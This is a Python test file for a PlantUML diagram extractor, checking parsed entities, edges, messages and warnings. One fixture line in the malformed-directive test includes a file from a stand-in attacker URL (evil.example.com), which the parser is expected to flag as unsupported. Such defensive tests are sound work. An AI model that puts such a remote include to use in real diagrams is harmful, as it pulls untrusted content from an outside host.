"""Tests for PlantUML conservative extraction and parsing."""

from __future__ import annotations

from collections import Counter
from pathlib import Path

from agent_app.plantuml import extract_diagrams, parse_diagram


def test_space_fractions_13_diagrams_and_view_counts(
    space_fractions_paths: tuple[Path, Path],
) -> None:
    _doc_path, views_path = space_fractions_paths
    text = views_path.read_text(encoding="utf-8")
    diagrams, warnings = extract_diagrams(text, "views")
    assert len(diagrams) == 13
    assert [d["name"] for d in diagrams] == [
        "UseCaseDiagram",
        "ClassDiagram",
        "ObjectDiagram",
        "StateDiagram",
        "ActivityDiagram",
        "SequenceDiagram1",
        "SequenceDiagram2",
        "CollaborationDiagram1",
        "CollaborationDiagram2",
        "PackageDiagram",
        "ComponentDiagram",
        "DeploymentDiagram",
        "ContainerDiagram",
    ]
    assert [d["id"] for d in diagrams] == [f"D-{i:03d}" for i in range(1, 14)]

    view_counts = Counter(d["view"] for d in diagrams)
    assert view_counts == {
        "ScenarioView": 1,
        "LogicView": 3,
        "ProcessView": 5,
        "DevelopmentView": 2,
        "PhysicalView": 2,
    }

    # Check specific diagram extractions
    uc = diagrams[0]
    actors = {e["name"]: e for e in uc["entities"] if e["kind"] == "actor"}
    assert "EndUser" in actors
    assert "Admin" in actors
    usecases = {e["name"] for e in uc["entities"] if e["kind"] == "usecase"}
    assert usecases == {"PlayGame", "ViewScore", "UpdateQuestions", "ViewHelp"}

    cls_diag = diagrams[1]
    classes = {e["name"]: e for e in cls_diag["entities"] if e["kind"] == "class"}
    assert set(classes.keys()) == {"Game", "Question", "User", "Admin"}
    assert any("play()" in m for m in classes["Game"]["members"])

    # ObjectDiagram preserves declared_kind=Object separately from participant syntax
    obj_diag = diagrams[2]
    assert obj_diag["declared_kind"] == "Object"
    assert len(obj_diag["entities"]) == 4

    state_diag = diagrams[3]
    assert len(state_diag["transitions"]) == 4

    act_diag = diagrams[4]
    assert len(act_diag["activity_steps"]) >= 6

    collab1 = diagrams[7]
    assert len(collab1["notes"]) == 1
    assert "Play Game" in collab1["notes"][0]["text"]
    _ = warnings


def test_duplicate_names_malformed_directives_and_no_diagrams() -> None:
    text = """
## ProcessView
@startuml DupName
participant A
participant B
A->>B: ping
!include https://evil.example.com/secret.puml
unknown syntax line here
@enduml

@startuml DupName
participant C
C->A: pong
@enduml

@startuml UnclosedBlock
participant D
"""
    diagrams, warnings = extract_diagrams(text, "views")
    assert len(diagrams) == 2
    assert diagrams[0]["id"] == "D-001"
    assert diagrams[1]["id"] == "D-002"
    assert diagrams[0]["name"] == "DupName"
    assert diagrams[1]["name"] == "DupName"
    assert any("!include" in u["text"] for u in diagrams[0]["unknown_lines"])
    assert any("unknown syntax" in u["text"] for u in diagrams[0]["unknown_lines"])
    codes = {w["code"] for w in warnings}
    assert "UNSUPPORTED_DIRECTIVE" in codes
    assert "MALFORMED_DIAGRAM" in codes

    empty_diags, empty_warns = extract_diagrams("# Just Markdown\nNo UML here.\n", "views")
    assert empty_diags == []
    assert empty_warns == []


def test_parse_diagram_standalone() -> None:
    raw = "@startuml Tiny\nactor User\nUser -> System : hello\n@enduml"
    diag = parse_diagram(
        raw, {"source_id": "views", "start_line": 10, "end_line": 13}, "ScenarioView", "UseCase"
    )
    assert diag["name"] == "Tiny"
    assert diag["view"] == "ScenarioView"
    assert diag["declared_kind"] == "UseCase"
    assert len(diag["entities"]) == 1


def test_qa_regressions_sequence_messages_usecase_edges_and_package_classes(
    space_fractions_paths: tuple[Path, Path],
) -> None:
    _doc_path, views_path = space_fractions_paths
    text = views_path.read_text(encoding="utf-8")
    diagrams, _warnings = extract_diagrams(text, "views")
    by_name = {d["name"]: d for d in diagrams}

    # Bug 4: EndUser -- (PlayGame) must not be treated as "end" activity step
    uc = by_name["UseCaseDiagram"]
    assert uc["inferred_kind"] == "UseCase"
    assert uc["activity_steps"] == []
    assert len(uc["edges"]) == 4
    assert {(e["source"], e["target"]) for e in uc["edges"]} == {
        ("EndUser", "PlayGame"),
        ("EndUser", "ViewScore"),
        ("EndUser", "ViewHelp"),
        ("Admin", "UpdateQuestions"),
    }

    # Bug 3: Sequence/Collaboration messages without spaces around ->> must all be parsed
    msg_counts = [
        len(by_name["SequenceDiagram1"]["messages"]),
        len(by_name["SequenceDiagram2"]["messages"]),
        len(by_name["CollaborationDiagram1"]["messages"]),
        len(by_name["CollaborationDiagram2"]["messages"]),
    ]
    assert msg_counts == [8, 2, 8, 2]
    for dname in (
        "SequenceDiagram1",
        "SequenceDiagram2",
        "CollaborationDiagram1",
        "CollaborationDiagram2",
    ):
        assert by_name[dname]["inferred_kind"] == "Sequence"

    # Zero unknown lines across all 13 Space Fractions diagrams
    for d in diagrams:
        assert d["unknown_lines"] == [], (
            f"Unexpected unknown_lines in {d['name']}: {d['unknown_lines']}"
        )

    # Bug 19: PackageDiagram keeps both packages and same-named nested classes
    pkg_diag = by_name["PackageDiagram"]
    pkgs = {e["name"] for e in pkg_diag["entities"] if e["kind"] == "package"}
    classes = {(e["name"], e["scope"]) for e in pkg_diag["entities"] if e["kind"] == "class"}
    assert pkgs == {"Game", "User", "Admin"}
    assert classes == {
        ("Game", "Game"),
        ("Question", "Game"),
        ("User", "User"),
        ("Admin", "Admin"),
    }


def test_component_brackets_hyphenated_names_and_styled_arrows() -> None:
    """Regression test for V2-2 ([A] --> [B], web-app --> db-main) and V2-10 styled/lost arrows."""
    raw = """@startuml ComponentAndArrows
[WebApp] --> [Database] : SQL
[API Gateway] -> [WebApp] : HTTP
web-app --> db-main : reads
A -[#red]> B : alert
A ->x B : lost
A <|--- B : inherits
@enduml
"""
    diag = parse_diagram(
        raw,
        {"source_id": "views", "start_line": 1, "end_line": 8},
        "DevelopmentView",
        "Component",
    )
    assert diag["unknown_lines"] == []
    edges = {(e["source"], e["target"], e["label"]) for e in diag["edges"]}
    assert ("WebApp", "Database", "SQL") in edges
    assert ("API Gateway", "WebApp", "HTTP") in edges
    assert ("web-app", "db-main", "reads") in edges
    assert ("A", "B", "alert") in edges
    assert ("A", "B", "lost") in edges
    assert ("A", "B", "inherits") in edges

    # V4-9: [WebApp] --> [Database] creates component entities & Component kind
    standalone_raw = "@startuml Comp\n[WebApp] --> [Database] : SQL\n@enduml\n"
    comp_diags, comp_warns = extract_diagrams(standalone_raw, "views")
    assert len(comp_diags) == 1
    comp_diag = comp_diags[0]
    assert comp_diag["inferred_kind"] == "Component"
    comp_entities = {(e["kind"], e["name"]) for e in comp_diag["entities"]}
    assert comp_entities == {("component", "WebApp"), ("component", "Database")}
    assert not any(w["code"] == "UNRESOLVED_EDGE_ENDPOINT" for w in comp_warns)
